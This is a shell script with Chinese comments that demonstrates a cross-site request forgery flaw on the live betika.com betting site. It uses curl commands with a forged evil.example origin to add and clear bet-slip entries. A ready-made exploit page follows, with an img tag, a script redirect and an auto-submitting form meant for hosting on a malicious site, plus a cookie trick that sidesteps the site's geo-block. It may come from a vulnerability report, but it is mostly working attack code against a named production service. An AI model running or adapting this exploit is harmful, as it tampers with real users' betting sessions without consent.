# Betika /lite/{locale} betslip 状态写端点 CSRF（无 token / 无 Origin-Referer 校验）
# 前置：地域门禁 cookie 可由客户端自设；PHPSESSID 为服务端新发的匿名会话（自造/固定亦可）
UA="${ARTEX_UA:-Mozilla/5.0}"
HOST="https://www.betika.com"
LC="en-ke"
GEO="btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1"

# ---------- 0) 取一个匿名会话 ----------
curl -sk -A "$UA" -c jar.txt -b "$GEO" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$HOST/lite/$LC/"
# 期望 200 + 真页面体积（约 200KB）；若 ~6.4KB 说明拿到了地域封锁页 → 地域 cookie 没带对
grep PHPSESSID jar.txt

# ---------- 1) 跨源 POST 写入投注单（简单请求，无预检） ----------
curl -sk -A "$UA" -b jar.txt -b "$GEO" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' \
  -H 'Referer: https://evil.example/x.html' \
  -H 'Sec-Fetch-Site: cross-site' \
  -D - -o /dev/null \
  --data 'match_id=910013&sub_type_id=1&pos=1' \
  "$HOST/lite/$LC/betslip/add"
# 判据：HTTP/2 201；响应头只有 cf-ray / content-type / x-host，无 Access-Control-Allow-*

# 验证真的落进该会话的投注单
curl -sk -A "$UA" -b jar.txt -b "$GEO" "$HOST/lite/$LC/betslip" -o betslip.html -w '%{http_code} %{size_download}\n'
grep -o '910013' betslip.html | head        # 期望命中；同理可 grep '910013=1'

# ---------- 2) 跨源 GET 清空投注单（GET 型 CSRF，SameSite=Lax 也拦不住顶层导航） ----------
# 清空前先放个哨兵并记录体积
curl -sk -A "$UA" -b jar.txt -b "$GEO" -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Origin: https://evil.example' -H 'Referer: https://evil.example/' -H 'Sec-Fetch-Site: cross-site' \
  --data 'match_id=910021&sub_type_id=1&pos=1' "$HOST/lite/$LC/betslip/add" -o /dev/null
curl -sk -A "$UA" -b jar.txt -b "$GEO" "$HOST/lite/$LC/betslip" -o before.html -w 'before: %{size_download}\n'
grep -c '910021=1' before.html

curl -sk -A "$UA" -b jar.txt -b "$GEO" \
  -H 'Origin: https://evil.example' -H 'Referer: https://evil.example/' -H 'Sec-Fetch-Site: cross-site' \
  -D - -o /dev/null "$HOST/lite/$LC/betslip/clearslip"
# 判据：HTTP/2 302  Location: https://www.betika.com/lite/en-ke/betslip

curl -sk -A "$UA" -b jar.txt -b "$GEO" "$HOST/lite/$LC/betslip" -o after.html -w 'after: %{size_download}\n'
grep -c '910021=1' after.html    # 期望 0；页面体积变小（实测 210266B → 201631B）

# ---------- 3) 阴性对照：确认 201/302 不是通配 catch-all ----------
curl -sk -A "$UA" -b jar.txt -b "$GEO" -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$HOST/lite/$LC/zzq-notexist-6115/add"
# 期望 200 / 0B

# ---------- 最小跨源利用页（投放到恶意站点即可触发 GET 型清空） ----------
# <img src="https://www.betika.com/lite/en-ke/betslip/clearslip">
# 或 <script>location='https://www.betika.com/lite/en-ke/betslip/clearslip'</script>
# 预置选择用表单：
# <form id=f method=POST action="https://www.betika.com/lite/en-ke/betslip/add">
#   <input name=match_id value=910013><input name=sub_type_id value=1><input name=pos value=1>
# </form><script>f.submit()</script>

# ---------- 判据汇总 ----------
# 成立：跨源 POST 201 + betslip 页命中 match_id；跨源 GET clearslip 302 + 哨兵 1→0；无任何 CSRF token
# 不成立：betslip 端点回 403/419 或要求 token；clear 不改变页面状态；随机路径与目标路径响应同型（catch-all）